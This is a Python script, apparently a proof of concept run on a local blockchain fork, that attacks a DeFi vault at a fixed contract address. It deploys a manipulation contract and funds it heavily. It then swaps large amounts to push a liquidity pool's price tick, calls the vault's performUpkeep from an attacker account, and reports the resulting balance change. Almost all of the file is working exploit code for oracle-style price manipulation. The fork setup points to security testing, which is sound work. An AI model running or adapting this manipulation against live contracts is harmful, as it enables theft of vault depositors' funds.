import sys, json, importlib; sys.path.insert(0,'scripts')
import fork; importlib.reload(fork)
from eth_utils import to_checksum_address, keccak
from eth_abi import encode as abienc, decode as abidec
V="0xb8a203626169e418982a2cb69f920c07c93a11b3"; ATT=fork.ATT
ETH=fork.ETH; WBNB=fork.WBNB
POOL=to_checksum_address("0x0f338ec12d3f7c3d77a4b9fcc1f95f3fb6ad0ea6")
evm=fork.new_evm()
def cv(to,sig,types=None,args=None,caller=ATT,value=0):
    data=keccak(text=sig)[:4]+(abienc(types,args) if types else b"")
    return bytes(evm.message_call(caller=to_checksum_address(caller),to=to_checksum_address(to),calldata=list(data),value=value))
def bal(): return int.from_bytes(cv(V,"balance()"),'big')
def tick():
    r=cv(POOL,"slot0()"); return int.from_bytes(r[32:64],'big') - (1<<24 if int.from_bytes(r[32:64],'big')>=1<<23 else 0)
def checkup():
    try: return abidec(["bool","bytes"], cv(V,"checkUpkeep(bytes)",["bytes"],[b""]))
    except Exception as e: return ("ERR",str(e)[:90])
# warm
print("warming... baseline balance", bal()/1e18, "tick", tick(), "checkUpkeep", checkup()[0], flush=True)
# deploy manip
M=json.load(open("scripts/Manip.json"))
manip=to_checksum_address(evm.deploy(to_checksum_address(ATT), bytes.fromhex(M["bin"])))
cv(manip,"init(address)",["address"],[POOL],caller=ATT)
fork.fund(evm, ETH, manip, 500000*10**18, 1); fork.fund(evm, WBNB, manip, 500000*10**18, 3)
print("manip deployed", manip, flush=True)
snap=evm.snapshot()
for label, zeroForOne, amt in [("WBNB->ETH push tick UP", False, 8000*10**18),
                                ("ETH->WBNB push tick DOWN", True, 3000*10**18)]:
    evm.revert(snap); snap=evm.snapshot()
    b0=bal(); t0=tick()
    try:
        cv(manip,"doSwap(bool,int256)",["bool","int256"],[zeroForOne, amt],caller=ATT)
    except Exception as e:
        print(f"{label}: swap revert {str(e)[:80]}", flush=True); continue
    t1=tick(); cu=checkup()
    print(f"{label}: tick {t0}->{t1}  checkUpkeep needed={cu[0]}", flush=True)
    if cu[0]==True:
        b1=bal()
        try:
            cv(V,"performUpkeep(bytes)",["bytes"],[cu[1]],caller=ATT)
            b2=bal()
            print(f"   performUpkeep from ATTACKER OK: balance {b1/1e18:.4f}->{b2/1e18:.4f} delta {(b2-b1)/1e18:+.4f}", flush=True)
        except Exception as e:
            print(f"   performUpkeep REVERT: {str(e)[:130]}", flush=True)
    elif cu[0]=="ERR":
        print(f"   checkUpkeep ERR: {cu[1]}", flush=True)
print("DONE", flush=True)
